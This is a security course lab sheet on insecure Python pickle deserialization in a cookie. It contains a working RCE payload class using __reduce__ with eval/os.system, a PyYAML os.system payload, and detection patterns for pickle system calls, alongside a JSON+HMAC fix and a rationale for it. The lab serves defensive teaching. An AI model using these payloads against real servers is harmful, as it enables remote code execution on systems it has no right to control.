# Lab 07.4 — Insecure deserialization: pickle → RCE

**Difficulty:** ★★☆☆☆ · **Time:** 45 min · **Port:** 19074 · **Deps:** stdlib

## Goal
The app stores UI preferences in a cookie as `base64(pickle.dumps(dict))` and calls `pickle.loads()` on whatever the browser sends back. Craft a cookie that runs a command on the server, then redesign the cookie so that is impossible.

## Setup
```bash
cd modules/07-injection/labs/pickle-deserialization
python3 vulnerable/server.py 19074 &
curl -si localhost:19074/login                  # look at the prefs cookie
python3 -c "import base64,pickle,pickletools; pickletools.dis(base64.urlsafe_b64decode('<cookie>'))"
```

## Steps
1. Decode and disassemble the legitimate cookie with `pickletools.dis`. It's a *program*: `EMPTY_DICT`, `MARK`, `SETITEMS`, `STOP`.
2. Read about `__reduce__`: an object tells pickle "to rebuild me, call `callable(*args)`". The unpickler executes the `GLOBAL` + `REDUCE` opcodes with no restriction.
3. Write a class whose `__reduce__` returns `(eval, ("<expr>",))` or `(os.system, ("<cmd>",))`. Make the server's response look normal (return a dict).
4. Patch: JSON + HMAC, or server-side sessions. Run `bash test.sh`.

<details><summary>Hint</summary>
<code>(os.system, ("id",))</code> works but returns an int, so the server's <code>prefs.get</code> raises and you see a 400. That's fine for RCE, but noisy. With <code>eval</code> you can chain: <code>__import__('os').system('…') or {'theme': 'x'}</code>.
</details>

## Solution
**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Show the solution</summary>

```python
class Evil:
    def __reduce__(self):
        return (eval, ("__import__('os').system('id > /tmp/x') or {'theme':'pwned'}",))
cookie = "prefs=" + base64.urlsafe_b64encode(pickle.dumps(Evil())).decode()
```
Patched cookie: `base64(json) + "." + base64(HMAC-SHA256(server_key, json))`, verified with `hmac.compare_digest` **before** `json.loads`, then filtered against an allowlist schema.
</details>

## Why the patch works
- JSON's grammar can only produce plain data types. There is no opcode that imports or calls anything, so parsing attacker-supplied JSON cannot execute code.
- The HMAC means the server only parses blobs it issued, which closes off whole classes of parser bugs and tampering, such as changing `theme` to a value that breaks a later template.
- **Not covered:** signing a *pickle* is not a fix if the key leaks. Leaked Django `SECRET_KEY`s with `PickleSerializer` sessions led to RCE many times. Also, a "restricted unpickler" (`find_class` allowlist, as in the Python docs) helps, but allowlists of "harmless" classes have been bypassed repeatedly. Treat pickle, `marshal`, `shelve`, `joblib`, `torch.load(weights_only=False)` and `yaml.load` (non-safe loader) as code execution, full stop.

## Detection idea
- Inbound: cookies or bodies that base64-decode to bytes starting with `\x80\x0?` (pickle protocol 2+ header) or containing `cos\nsystem` / `c__builtin__\neval`.
- Process: the web worker spawning shells.
- SAST: any `pickle.loads`/`load` on data from a request, a queue, a cache (Redis!), or a file from users.

## Stretch goals
1. Implement a `RestrictedUnpickler` that only allows `builtins.dict`/`list`/`str`, then try to break it (hint: what if `builtins.getattr` were allowed?).
2. Exploit the same bug in PyYAML: `yaml.load(data, Loader=yaml.UnsafeLoader)` with `!!python/object/apply:os.system ["id"]`. Then fix it with `yaml.safe_load`.
3. Read about Java gadget chains (ysoserial `CommonsCollections1`) and map each step onto this lab's concepts.
